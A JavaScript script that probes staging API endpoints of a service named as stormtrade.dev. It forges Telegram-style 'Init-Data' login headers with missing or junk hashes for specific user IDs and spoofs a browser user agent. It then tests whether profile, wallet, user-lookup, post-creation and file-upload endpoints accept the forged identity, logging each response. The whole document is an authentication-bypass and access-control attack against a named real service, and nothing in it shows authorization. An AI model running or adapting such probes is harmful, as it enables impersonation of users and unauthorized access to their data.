const AC='https://academy.stage.stormtrade.dev';
const ST='https://api.stage.stormtrade.dev';
const UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131 Safari/537.36';
const sleep=ms=>new Promise(r=>setTimeout(r,ms));
function idata(id,hash){const u=encodeURIComponent(JSON.stringify({id:id,first_name:'x',last_name:'',username:'x',language_code:'en'}));const b=`user=${u}&auth_date=${Math.floor(Date.now()/1000)}`;return hash===null?b:b+`&hash=${hash}`;}
async function req(tag,url,opts){try{const r=await fetch(url,opts);const t=await r.text();console.log('PROBE',tag,'STATUS',r.status,'LEN',t.length,'BODY',t.slice(0,220).replace(/\n/g,' '));}catch(e){console.log('PROBE',tag,'ERR',String(e).slice(0,120));}await sleep(1200);}
(async()=>{
 for(const id of [1,777,94184115,8186486708,7764719532]){
  for(const hs of [null,'deadbeef']){
   await req('ac_profile_'+id+'_'+(hs?'junk':'nohash'), AC+'/api/v1/profile',{headers:{'Init-Data':idata(id,hs),'user-agent':UA,'accept':'application/json'}});
  }
 }
 await req('ac_courses', AC+'/api/v1/courses',{headers:{'Init-Data':idata(1,null),'user-agent':UA,'accept':'application/json'}});
 await req('ac_tonproof', AC+'/api/v1/ton-proof/payload',{headers:{'Init-Data':idata(1,null),'user-agent':UA,'accept':'application/json'}});
 await req('ac_patch_empty', AC+'/api/v1/profile',{method:'PATCH',headers:{'Init-Data':idata(1,null),'user-agent':UA,'content-type':'application/json'},body:'{}'});
 await req('ac_connect_empty', AC+'/api/v1/ton-proof/connect',{method:'POST',headers:{'Init-Data':idata(1,null),'user-agent':UA,'content-type':'application/json'},body:'{}'});
 for(const id of [1,94184115]){
  await req('st_users_me_'+id, ST+'/api/telegram/users/me',{headers:{'Init-Data':idata(id,null),'user-agent':UA,'accept':'application/json'}});
  await req('st_users_'+id, ST+'/api/telegram/users/'+id,{headers:{'Init-Data':idata(id,null),'user-agent':UA,'accept':'application/json'}});
 }
 await req('st_hcw_1', ST+'/api/telegram/users/1/has-connected-wallet',{headers:{'Init-Data':idata(1,null),'user-agent':UA,'accept':'application/json'}});
 await req('st_posts_empty', ST+'/api/telegram/posts/create',{method:'POST',headers:{'Init-Data':idata(1,null),'user-agent':UA,'content-type':'application/json'},body:'{}'});
 await req('st_config', ST+'/api/config',{headers:{'user-agent':UA}});
 for(const q of ['', '?courseId=100', '?courseId=1']){
  try{const f=new FormData();f.append('file',new Blob(['kuro-benign'],{type:'text/plain'}),'kuro.txt');if(q)f.append('courseId',q.split('=')[1]);const r=await fetch(AC+'/api/v1/share'+q,{method:'POST',headers:{'Init-Data':idata(1,null),'user-agent':UA},body:f});const t=await r.text();console.log('PROBE ac_share'+q,'STATUS',r.status,'LEN',t.length,'BODY',t.slice(0,160).replace(/\n/g,' '));}catch(e){console.log('PROBE ac_share'+q,'ERR',String(e).slice(0,100));}
  await sleep(1200);
 }
})();
